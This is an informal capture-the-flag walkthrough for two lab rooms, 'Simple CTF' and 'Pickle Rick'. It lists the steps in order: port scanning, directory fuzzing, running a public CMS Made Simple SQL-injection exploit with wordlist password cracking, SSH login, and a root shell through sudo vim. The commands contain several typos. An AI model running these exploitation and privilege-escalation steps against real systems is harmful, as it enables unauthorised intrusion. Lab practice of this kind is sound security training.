# 1.Room : Simple CTF
## Procedure
1. `nmap -Sv -p- <ip>`
  open port (22,80,2222)
2. enum the 80 :  `ffuf http://<ip>/FUZZ -w usr/share/wordlist/seclists/Discovery/web-content/raft-*.txt`
  found : simple 
3. open firefox : `http://<ip>/simple`
  found vulnerable version : `cms version 2.0.8`
4. search vulunerablity: ` searchsploit cms 2.0.8 `
    found : CMS Made Simple < 2.2.10 - SQL Injection | php/webapps/46635.py

5. search location : `locate php/webapps/46635.py` if error through  then `sudo updatedb`
   
6. mount : `copy /usr/share/exploitdb/exploits/php/webapps/46635.py .`

7. run payload : ` python2 46635.py -u http://<ip>/simple --crack -w /usr/share/wordlists/rockyou.txt `
  found - user:mitch, pass:secret 
8. ssh : `ssh mitch@<ip> -p 2222`
  found: user flag
9.privilege esclate : try `sudo -l`
  found hint: no password use : /bin/sh/vim
10. firefox: `https://gtfobins.org/` in filter : vim
  found : ` vim -c ':py ...'` replace the py into `!/bin/sh`
11. run : `vim -c ':!bin/sh'`
12. find root flag : `cat /root/root.txt`
  found: root flag

# 2.Room: Pickle rick
## Procedure:
1. `nmap -sS -p- <ip>`
2.  enum the port 80 :  `ffuf http://<ip>/FUZZ -w usr/share/wordlist/seclists/Discovery/web-content/raft-*.txt`
  found: `assets` - http://<ip>/assets - in that seems like .js, .css, few files so need the enum advance levle 
3. view source found username : `R1ckRul3s`
4. manully check robots.txt - `http://<ip>/robots.txt` - found : `Wubbalubbadubdub` - password
5. `ffuf http://<ip>/FUZZ -w usr/share/wordlist/seclists/Discovery/web-content/raft-*.txt -e .php, .html, .txt`
  found:`login.php`
6. `http://<ip>/login.php` -> login use the username & password
7. commands:
   - ls
   - cat Sup3rS3cretPickl3Ingred.txt : blocked
   - less Sup3rS3cretPickl3Ingred.txt ; found flag1
   - sudo -l : got clue
   - ls ../../
   - ls /home/rick/  : found : second ingredients
   - less "/home/rick/second ingredients" : found flag2
   - sudo /root : found 3rd.txt
   - sudo less /root/3rd.txt : found flag3
    
    
 


   
 
